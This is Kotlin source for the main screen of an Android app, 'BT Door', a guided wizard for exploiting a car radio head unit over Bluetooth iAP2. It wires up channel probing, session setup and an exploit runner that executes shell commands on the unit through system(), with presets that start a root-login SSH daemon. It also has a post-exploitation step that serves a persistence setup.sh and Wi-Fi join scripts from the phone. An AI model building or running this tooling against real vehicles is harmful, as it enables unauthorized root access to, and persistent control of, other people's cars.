package com.toyobaru.btdoor

import android.app.Activity
import android.app.AlertDialog
import android.content.ClipData
import android.content.ClipboardManager
import android.content.Intent
import android.os.Bundle
import android.provider.Settings
import android.view.View
import android.widget.AdapterView
import android.widget.ArrayAdapter
import android.widget.Button
import android.widget.CheckBox
import android.widget.EditText
import android.widget.ProgressBar
import android.widget.Spinner
import android.widget.TextView
import com.toyobaru.btdoor.bt.BtHelpers
import com.toyobaru.btdoor.bt.RfcommLink
import com.toyobaru.btdoor.guide.StepStatus
import com.toyobaru.btdoor.guide.Steps
import com.toyobaru.btdoor.guide.WizardState
import com.toyobaru.btdoor.iap2.ExploitRunner
import com.toyobaru.btdoor.iap2.FtDatagram
import com.toyobaru.btdoor.iap2.Iap2Link
import com.toyobaru.btdoor.iap2.Iap2Session
import com.toyobaru.btdoor.post.HttpScriptServer
import com.toyobaru.btdoor.post.ScriptGen
import java.text.SimpleDateFormat
import java.util.Date
import java.util.Locale
import java.util.UUID

/**
 * UI del asistente paso a paso (guide/WizardState + guide/Steps). La lógica de
 * protocolo vive en bt/ e iap2/ sin cambios; aquí solo vinculación y guía.
 */
class MainActivity : Activity() {
    private val ts = SimpleDateFormat("HH:mm:ss.SSS", Locale.US)

    private lateinit var wizard: WizardState
    private val hintOverride = HashMap<String, String>()

    private lateinit var tvLog: TextView
    private lateinit var tvProgress: TextView
    private lateinit var pbProgress: ProgressBar
    private lateinit var btnPrev: Button
    private lateinit var btnNext: Button
    private lateinit var llLog: View
    private lateinit var spinnerDevices: Spinner
    private lateinit var etCustomUuids: EditText
    private lateinit var etChannel: EditText
    private lateinit var etHexTx: EditText
    private lateinit var etCommand: EditText
    private lateinit var etSystem: EditText
    private lateinit var etGroom: EditText
    private lateinit var etDataCtrl: EditText
    private lateinit var etAttempts: EditText
    private lateinit var etSsid: EditText
    private lateinit var etPsk: EditText
    private lateinit var etIface: EditText
    private lateinit var etPubkey: EditText
    private lateinit var etPort: EditText
    private lateinit var tvConnStatus: TextView
    private lateinit var tvSessionStatus: TextView
    private lateinit var tvExploitStatus: TextView
    private lateinit var tvRounds: TextView
    private lateinit var tvSetupPreview: TextView
    private lateinit var tvServerLog: TextView
    private lateinit var tvPhoneIps: TextView
    private lateinit var btnServer: Button
    private lateinit var btnConnectWinner: Button

    private lateinit var link: RfcommLink
    private lateinit var session: Iap2Session
    private lateinit var httpServer: HttpScriptServer
    private var sessionActive = false
    private var serverRunning = false
    private var oracleHit = false
    private var bonded: List<android.bluetooth.BluetoothDevice> = emptyList()
    private var winnerUuid: UUID? = null

    private fun log(msg: String) {
        val line = "[${ts.format(Date())}] $msg"
        runOnUiThread {
            val cur = tvLog.text.toString()
            val capped = if (cur.length > 400_000) cur.substring(cur.length - 200_000) else cur
            tvLog.text = capped + line + "\n"
        }
    }

    private fun logRxHex(bytes: ByteArray) {
        log("RX ${bytes.size}B: ${BtHelpers.bytesToHex(bytes)} | ${Iap2Link.describeRaw(bytes)}")
    }

    private fun ui(block: () -> Unit) = runOnUiThread(block)

    private fun resId(name: String): Int = resources.getIdentifier(name, "id", packageName)

    /** Vincula los checkboxes cb_<paso>_<item> del layout con el estado del wizard. */
    private fun bindChecks(stepId: String) {
        for (item in Steps.CHECK_ITEMS[stepId] ?: emptyList()) {
            val rid = resId("cb_${stepId}_$item")
            if (rid == 0) continue
            val cb = findViewById<CheckBox>(rid)
            cb.isChecked = wizard.isChecked(stepId, item)
            cb.setOnCheckedChangeListener { _, v ->
                wizard.setCheck(stepId, item, v)
                render()
            }
        }
    }

    /** Auto-marca un check desde un evento real (conexión, NORMAL, disparo…). */
    private fun autoCheck(stepId: String, item: String) {
        if (wizard.isChecked(stepId, item)) return
        wizard.setCheck(stepId, item, true)
        val rid = resId("cb_${stepId}_$item")
        if (rid != 0) findViewById<CheckBox>(rid).isChecked = true
        render()
    }

    private fun hint(stepId: String, text: String) {
        hintOverride[stepId] = text
        render()
    }

    private fun render() {
        tvProgress.text = wizard.progressLabel()
        pbProgress.progress = (wizard.progressFraction() * 100).toInt()
        for ((i, s) in wizard.stepsList.withIndex()) {
            findViewById<View>(resId("step_${s.id}")).visibility =
                if (i == wizard.index) View.VISIBLE else View.GONE
            val st = findViewById<TextView>(resId("st_${s.id}"))
            st.text = when (wizard.status(s.id)) {
                StepStatus.DONE -> "✅ Done"
                StepStatus.ACTIVE ->
                    if (wizard.satisfied(s)) "🔵 In progress — ready for Next ▶" else "🔵 In progress"
                StepStatus.PENDING -> "⬜ Pending"
            }
            findViewById<TextView>(resId("th_${s.id}")).text =
                hintOverride[s.id] ?: Steps.HINT[s.id] ?: ""
        }
        btnPrev.isEnabled = !wizard.isFirst
        val sat = wizard.satisfiedCurrent()
        btnNext.isEnabled = sat && !wizard.isLast
        btnNext.text = when {
            wizard.isLast -> "End — copy the evidence from the log"
            sat -> "Next ▶"
            else -> "Complete the checks for this step"
        }
    }

    @android.annotation.SuppressLint("MissingPermission")
    private fun refreshDevices() {
        val ad = BtHelpers.adapter(this)
        bonded = if (ad != null && ad.isEnabled) {
            try {
                ad.bondedDevices?.toList() ?: emptyList()
            } catch (t: Throwable) {
                log("bondedDevices: ${t.javaClass.simpleName}: ${t.message}")
                emptyList()
            }
        } else {
            emptyList()
        }
        val names = bonded.map { "${it.name ?: "?"} (${it.address})" }
        spinnerDevices.adapter = ArrayAdapter(this, android.R.layout.simple_spinner_item, names)
        log("bonded: ${names.size}")
        if (names.isEmpty()) {
            hint("pair", "No bonded devices — pair the radio first (above).")
        }
    }

    private fun selectedDevice(): android.bluetooth.BluetoothDevice? {
        val i = spinnerDevices.selectedItemPosition
        if (i < 0 || i >= bonded.size) {
            log("select a bonded device first")
            return null
        }
        return bonded[i]
    }

    private fun probeUuids(): List<UUID> {
        val out = ArrayList(BtHelpers.DEFAULT_PROBE)
        val custom = etCustomUuids.text.toString().trim()
        if (custom.isNotEmpty()) {
            for (part in custom.split(",")) {
                val t = part.trim()
                if (t.isEmpty()) continue
                try {
                    out.add(UUID.fromString(t))
                } catch (x: Throwable) {
                    log("invalid custom UUID: $t")
                }
            }
        }
        return out
    }

    override fun onCreate(savedInstanceState: Bundle?) {
        super.onCreate(savedInstanceState)
        setContentView(R.layout.activity_main)

        // ── wizard + restauración de progreso ──
        wizard = WizardState(Steps.defs())
        val prefs = getSharedPreferences("wizard", MODE_PRIVATE)
        wizard.importChecks(prefs.getStringSet("checks", emptySet()) ?: emptySet())
        wizard.restoreIndex(prefs.getInt("index", 0))

        // ── views ──
        tvLog = findViewById(R.id.tv_log)
        tvProgress = findViewById(R.id.tv_progress)
        pbProgress = findViewById(R.id.pb_progress)
        btnPrev = findViewById(R.id.btn_prev)
        btnNext = findViewById(R.id.btn_next)
        llLog = findViewById(R.id.ll_log)
        spinnerDevices = findViewById(R.id.spinner_devices)
        etCustomUuids = findViewById(R.id.et_custom_uuids)
        etChannel = findViewById(R.id.et_channel)
        etHexTx = findViewById(R.id.et_hex_tx)
        etCommand = findViewById(R.id.et_command)
        etSystem = findViewById(R.id.et_system)
        etGroom = findViewById(R.id.et_groom)
        etDataCtrl = findViewById(R.id.et_datactrl)
        etAttempts = findViewById(R.id.et_attempts)
        etSsid = findViewById(R.id.et_ssid)
        etPsk = findViewById(R.id.et_psk)
        etIface = findViewById(R.id.et_iface)
        etPubkey = findViewById(R.id.et_pubkey)
        etPort = findViewById(R.id.et_port)
        tvConnStatus = findViewById(R.id.tv_conn_status)
        tvSessionStatus = findViewById(R.id.tv_session_status)
        tvExploitStatus = findViewById(R.id.tv_exploit_status)
        tvRounds = findViewById(R.id.tv_rounds)
        tvSetupPreview = findViewById(R.id.tv_setup_preview)
        tvServerLog = findViewById(R.id.tv_server_log)
        tvPhoneIps = findViewById(R.id.tv_phone_ips)
        btnServer = findViewById(R.id.btn_server)
        btnConnectWinner = findViewById(R.id.btn_connect_winner)

        // textos guía (una vez)
        for ((sid, text) in Steps.INSTR) {
            val rid = resId("ti_$sid")
            if (rid != 0) findViewById<TextView>(rid).text = text
        }
        for (s in wizard.stepsList) bindChecks(s.id)

        // ── lógica subyacente (sin cambios de protocolo) ──
        link = RfcommLink(this) { log(it) }
        session = Iap2Session(link) { log(it) }
        httpServer = HttpScriptServer { log(it) }

        link.onBytes = { b ->
            logRxHex(b)
            if (sessionActive) session.feed(b)
        }
        link.onDisconnected = { ui { tvConnStatus.text = "disconnected" } }
        link.onConnected = {
            ui {
                tvConnStatus.text = "connected"
                hint("canal", "Channel open. Continue to the DETECT/session step.")
                autoCheck("canal", "conectado")
            }
        }

        httpServer.onRequest = { entry ->
            ui {
                tvServerLog.text = tvServerLog.text.toString() + entry + "\n"
                if (!oracleHit) {
                    oracleHit = true
                    hint("post", "✅ ORACLE: the radio made an HTTP request — end-to-end return channel " +
                        "confirmed. Add it to the evidence (step 7).")
                    wizard.setStatus("post", StepStatus.DONE)
                    render()
                }
            }
        }

        session.onStateChanged = { s ->
            ui {
                val ft = if (session.ftSessionId < 0) "auto" else Iap2Link.hex2(session.ftSessionId)
                tvSessionStatus.text = "session: $s  ftSession=0x$ft"
                if (s == Iap2Session.State.NORMAL) {
                    hint("sesion", "NORMAL reached — link ready for FileTransfer. " +
                        "Continue to the exploit.")
                    autoCheck("sesion", "normal")
                }
                render()
            }
        }

        // ── permisos ──
        val perms = BtHelpers.runtimePermissionsToRequest()
        if (perms.isNotEmpty() && !BtHelpers.hasBtPermissions(this)) {
            requestPermissions(perms, 1)
        }

        // ── navegación del asistente ──
        btnPrev.setOnClickListener { if (wizard.back()) render() }
        btnNext.setOnClickListener { if (wizard.next()) render() }
        val btnLogToggle = findViewById<Button>(R.id.btn_log_toggle)
        btnLogToggle.setOnClickListener {
            val show = llLog.visibility != View.VISIBLE
            llLog.visibility = if (show) View.VISIBLE else View.GONE
            btnLogToggle.text = if (show) "Hide log ▲" else "View log ▼"
        }
        findViewById<Button>(R.id.btn_copy_log).setOnClickListener {
            val cm = getSystemService(CLIPBOARD_SERVICE) as ClipboardManager
            cm.setPrimaryClip(ClipData.newPlainText("bt-door-log", tvLog.text))
            log("log copied to clipboard (${tvLog.text.length} chars)")
        }
        findViewById<Button>(R.id.btn_clear_log).setOnClickListener { tvLog.text = "" }
        bindAdv("btn_adv_canal", "ll_adv_canal")
        bindAdv("btn_adv_sesion", "ll_adv_sesion")
        bindAdv("btn_adv_expl", "ll_adv_expl")
        bindAdv("btn_adv_post", "ll_adv_post")

        // ── paso 2: emparejado ──
        spinnerDevices.onItemSelectedListener = object : AdapterView.OnItemSelectedListener {
            override fun onItemSelected(parent: AdapterView<*>?, view: View?, position: Int, id: Long) {
                if (position in bonded.indices) autoCheck("pair", "seleccion")
            }
            override fun onNothingSelected(parent: AdapterView<*>?) {}
        }
        findViewById<Button>(R.id.btn_refresh_devices).setOnClickListener { refreshDevices() }
        findViewById<Button>(R.id.btn_pair_settings).setOnClickListener {
            try {
                startActivity(Intent(Settings.ACTION_BLUETOOTH_SETTINGS))
            } catch (t: Throwable) {
                log("BT settings: ${t.message}")
            }
        }

        // ── paso 3: canal ──
        findViewById<Button>(R.id.btn_listen_caff).setOnClickListener {
            Thread {
                val ok = link.listen(BtHelpers.UUID_IAP2_ACC, "iAP2-acc")
                ui {
                    tvConnStatus.text = if (ok) "listening …cacaff" else "listen failed (see log)"
                    if (!ok) hint("canal", "Listen failed — see the log; the radio may not " +
                        "register that UUID. Try …cafe or the probe.")
                }
            }.start()
        }
        findViewById<Button>(R.id.btn_listen_cafe).setOnClickListener {
            Thread {
                val ok = link.listen(BtHelpers.UUID_IAP2_DEV, "iAP2-dev")
                ui {
                    tvConnStatus.text = if (ok) "listening …cafe" else "listen failed (see log)"
                    if (!ok) hint("canal", "Listen failed — see the log; try …cacaff or the probe.")
                }
            }.start()
        }
        findViewById<Button>(R.id.btn_probe_uuids).setOnClickListener {
            val dev = selectedDevice() ?: return@setOnClickListener
            val uuids = probeUuids()
            hint("canal", "Probe running… watch the log (OK/fail per UUID).")
            Thread {
                val res = link.probe(dev, uuids)
                ui {
                    val winner = res.firstOrNull { it.second == "OK" }?.first
                    if (winner != null) {
                        winnerUuid = winner
                        btnConnectWinner.visibility = View.VISIBLE
                        btnConnectWinner.text = "Connect with winning UUID (…${winner.toString().takeLast(12)})"
                        hint("canal", "Winning UUID: $winner — tap Connect with winning UUID " +
                            "and note it for the evidence.")
                    } else {
                        winnerUuid = null
                        btnConnectWinner.visibility = View.GONE
                        hint("canal", "No UUID responded (gap #1 expected on Denso). Try listen " +
                            "mode —the radio must initiate— or, if you already logged the " +
                            "evidence, check no-result and continue.")
                    }
                }
            }.start()
        }
        btnConnectWinner.setOnClickListener {
            val dev = selectedDevice() ?: return@setOnClickListener
            val w = winnerUuid
            if (w == null) {
                log("no winning UUID — run the probe first")
                return@setOnClickListener
            }
            Thread {
                val ok = link.connectUuid(dev, w)
                ui { tvConnStatus.text = if (ok) "connected ($w)" else "connect $w failed" }
            }.start()
        }
        findViewById<Button>(R.id.btn_connect_channel).setOnClickListener {
            val dev = selectedDevice() ?: return@setOnClickListener
            val ch = etChannel.text.toString().toIntOrNull()
            if (ch == null) {
                log("invalid channel")
                return@setOnClickListener
            }
            Thread {
                val ok = link.connectChannelHidden(dev, ch)
                ui { tvConnStatus.text = if (ok) "connected channel $ch" else "channel $ch failed" }
            }.start()
        }
        findViewById<Button>(R.id.btn_disconnect).setOnClickListener {
            link.close()
            sessionActive = false
            ui { tvConnStatus.text = "disconnected" }
            log("socket closed")
        }

        // ── paso 4: DETECT + sesión ──
        findViewById<Button>(R.id.btn_send_detect).setOnClickListener {
            val ok = link.send(Iap2Link.DETECT_MARKER)
            log("TX DETECT FF 55 02 00 EE 10 (ok=$ok)")
            hint("sesion", if (ok) "DETECT sent — any RX from the radio in the log? " +
                "If not, check advanced options (dataControl 00) or log the evidence."
            else "No socket connected — go back to the channel step.")
        }
        findViewById<CheckBox>(R.id.cb_initiate_detect).setOnCheckedChangeListener { _, v ->
            session.initiateDetect = v
            log(if (v) "DETECT mode: phone initiates (1 s retry)"
            else "DETECT mode: waiting for the radio (single echo)")
        }
        findViewById<Button>(R.id.btn_start_session).setOnClickListener {
            if (!link.running) {
                log("WARNING: no RFCOMM socket connected — session will have no pipe")
                hint("sesion", "No channel connected — go back to the previous step.")
            }
            val dc = etDataCtrl.text.toString().trim().removePrefix("0x").removePrefix("0X")
                .toIntOrNull(16)
            if (dc != null && dc in 0..255) {
                session.dataControl = dc
                log("dataControl DATA = 0x${Iap2Link.hex2(dc)}")
            } else {
                log("invalid dataControl hex ('$dc') — keeping 0x${Iap2Link.hex2(session.dataControl)}")
            }
            sessionActive = true
            session.start()
        }
        findViewById<Button>(R.id.btn_stop_session).setOnClickListener {
            sessionActive = false
            session.stop()
        }
        findViewById<Button>(R.id.btn_send_hex).setOnClickListener {
            try {
                val b = BtHelpers.hexToBytes(etHexTx.text.toString())
                val ok = link.send(b)
                log("TX ${b.size}B hex (ok=$ok): ${BtHelpers.bytesToHex(b)}")
            } catch (t: Throwable) {
                log("invalid hex: ${t.message}")
            }
        }

        // ── paso 5: exploit ──
        findViewById<Button>(R.id.btn_preset_sshd).setOnClickListener {
            etCommand.setText("/usr/sbin/sshd -p 5657 -o PermitRootLogin=yes")
        }
        findViewById<Button>(R.id.btn_preset_marker).setOnClickListener {
            etCommand.setText("touch /home/root/pwned_iap2")
        }
        findViewById<Button>(R.id.btn_preset_id).setOnClickListener {
            etCommand.setText("id > /home/root/pwned_iap2")
        }
        findViewById<Button>(R.id.btn_run_exploit).setOnClickListener {
            AlertDialog.Builder(this)
                .setTitle("⚠ Exploit — safety confirmation")
                .setMessage("Own unit, car parked or bench, RAM-only (if it fails, off ~3 min " +
                    "and recovers by itself).\n\nThe app NEVER flashes. Persistence " +
                    "(step 6) requires a prior verified backup of THAT unit.\n\nRun the FT chain?")
                .setPositiveButton("Run") { _, _ ->
                    autoCheck("exploit", "seguro")
                    runExploit()
                }
                .setNegativeButton("Cancel", null)
                .show()
        }

        // ── paso 6: post ──
        findViewById<Button>(R.id.btn_gen_rounds).setOnClickListener { genRounds() }
        findViewById<Button>(R.id.btn_gen_setup).setOnClickListener { genSetup() }
        btnServer.setOnClickListener { toggleServer() }

        tvPhoneIps.text = "Phone IPs: " + BtHelpers.ipv4List().joinToString(", ")
        refreshDevices()
        log("BT Door wizard ready — BT permissions OK=${BtHelpers.hasBtPermissions(this)}")
        render()
    }

    override fun onPause() {
        super.onPause()
        getSharedPreferences("wizard", MODE_PRIVATE).edit()
            .putInt("index", wizard.index)
            .putStringSet("checks", wizard.exportChecks())
            .apply()
    }

    private fun bindAdv(btnId: String, llId: String) {
        val b = findViewById<Button>(resId(btnId))
        val ll = findViewById<View>(resId(llId))
        b.setOnClickListener {
            val show = ll.visibility != View.VISIBLE
            ll.visibility = if (show) View.VISIBLE else View.GONE
            b.text = if (show) "⚙ Hide advanced" else "⚙ Advanced options"
        }
    }

    private fun runExploit() {
        val cmd = etCommand.text.toString()
        FtDatagram.validateCommand(cmd)?.let {
            tvExploitStatus.text = "invalid command: $it"
            hint("exploit", "Invalid command: $it — use a preset or free text ≤55 ASCII characters.")
            return
        }
        val sysHex = etSystem.text.toString().trim().removePrefix("0x").removePrefix("0X")
        val sys = try {
            sysHex.toLong(16)
        } catch (t: Throwable) {
            tvExploitStatus.text = "invalid &system hex"
            return
        }
        val groom = etGroom.text.toString().toIntOrNull() ?: 200
        val attempts = etAttempts.text.toString().toIntOrNull() ?: 3
        if (session.state != Iap2Session.State.NORMAL) {
            tvExploitStatus.text = "session not NORMAL (${session.state}) — start the iAP2 session first"
            hint("exploit", "Session not in NORMAL (${session.state}) — go back to step 4 " +
                "and reach NEGOTIATE→NORMAL before firing.")
            return
        }
        tvExploitStatus.text = "running…"
        hint("exploit", "FT chain running — the trigger is blind; when done verify " +
            "oracle (step 6) or DLT.")
        val cfg = ExploitRunner.Config(
            command = cmd, systemAddr = sys, groomCount = groom, attempts = attempts
        )
        ExploitRunner(session) { log(it) }.run(cfg) { outcome ->
            val msg = when (outcome) {
                is ExploitRunner.Outcome.LinkNotNormal -> "ABORT: session ≠ NORMAL"
                is ExploitRunner.Outcome.CommandInvalid -> "ABORT: invalid command: ${outcome.reason}"
                is ExploitRunner.Outcome.BadConfig -> "ABORT: ${outcome.reason}"
                is ExploitRunner.Outcome.Fired ->
                    "FIRED: ${outcome.attemptsUsed} attempts, ${outcome.datagrams} datagrams " +
                        "(tids ${outcome.tids}) — check oracles (DLT/hotspot/HTTP)"
            }
            ui {
                tvExploitStatus.text = msg
                when (outcome) {
                    is ExploitRunner.Outcome.Fired -> {
                        wizard.setStatus("exploit", StepStatus.DONE)
                        hint("exploit", "FIRED — verify the oracle (step 6) or the DLT. " +
                            "If the command was sshd and the radio is still alive: SSH root :5657.")
                    }
                    else -> hint("exploit", "Did not fire ($msg) — check the log; raise attempts " +
                        "(advanced) if adjacency did not converge (gap #7).")
                }
            }
            log("exploit: $msg")
        }
    }

    private fun wifiCfgFromUi(): ScriptGen.WifiConfig? {
        val ssid = etSsid.text.toString()
        val psk = etPsk.text.toString()
        val iface = etIface.text.toString().ifEmpty { "mlan0" }
        val ips = BtHelpers.ipv4List()
        val ip = ips.firstOrNull()
        if (ip == null) {
            log("no phone IP — enable WiFi/hotspot first")
            hint("post", "The phone has no IP — enable WiFi or hotspot and retry.")
            return null
        }
        val port = etPort.text.toString().toIntOrNull() ?: ScriptGen.DEFAULT_PORT
        return ScriptGen.WifiConfig(ssid, psk, iface, ip, port)
    }

    private fun genRounds() {
        val cfg = wifiCfgFromUi() ?: return
        val rounds = ScriptGen.wifiJoinRounds(cfg)
        val sb = StringBuilder()
        rounds.forEachIndexed { i, r ->
            val err = ScriptGen.checkCmd(r)
            sb.append("R").append(i + 1).append(" [").append(r.length).append(" chars] ")
                .append(if (err == null) "OK\n" else "TOO LONG: $err\n")
                .append("  ").append(r).append("\n")
        }
        ScriptGen.validateRounds(rounds)?.let { sb.append("WARNING: ").append(it).append("\n") }
        sb.append("Note: each round = one system() ≤55 chars; multi-round re-trigger " +
            "in the same live session is [bench GAP E.4].")
        tvRounds.text = sb.toString()
        httpServer.wifiScript = { ScriptGen.wifiScript(cfg) }
        log("wifi-join rounds generated (ip=${cfg.phoneIp} port=${cfg.port} iface=${cfg.iface})")
        hint("post", "Rounds generated — copy them and send from step 5 one by one " +
            "(each round = one system() ≤55). Also served at /wifi.sh.")
    }

    private fun genSetup() {
        val pk = etPubkey.text.toString().trim()
        ScriptGen.validatePubkey(pk)?.let {
            tvSetupPreview.text = "invalid pubkey: $it"
            return
        }
        val cfg = wifiCfgFromUi() ?: ScriptGen.WifiConfig("", "", "mlan0", "192.168.1.1")
        try {
            val sh = ScriptGen.setupSh(cfg, pk)
            tvSetupPreview.text = sh
            httpServer.setupScript = { sh }
            log("setup.sh generated (${sh.length} chars) — served by the server at /setup.sh")
            hint("post", "setup.sh generated and ready at /setup.sh — start the server and wait " +
                "for the radio request (oracle). Reminder: leaves persistence; only with " +
                "a prior verified backup.")
        } catch (e: IllegalArgumentException) {
            tvSetupPreview.text = "error: ${e.message}"
        }
    }

    private fun toggleServer() {
        if (serverRunning) {
            httpServer.stop()
            serverRunning = false
            btnServer.text = "Server ON"
        } else {
            val port = etPort.text.toString().toIntOrNull() ?: ScriptGen.DEFAULT_PORT
            if (httpServer.start(port)) {
                serverRunning = true
                btnServer.text = "Server OFF"
                tvServerLog.text = "oracle: HTTP requests from the HU ↓\n"
                hint("post", "Server ON on :$port — each GET from the radio tests the return " +
                    "channel end-to-end.")
            } else {
                log("server could not listen on :$port")
            }
        }
    }
}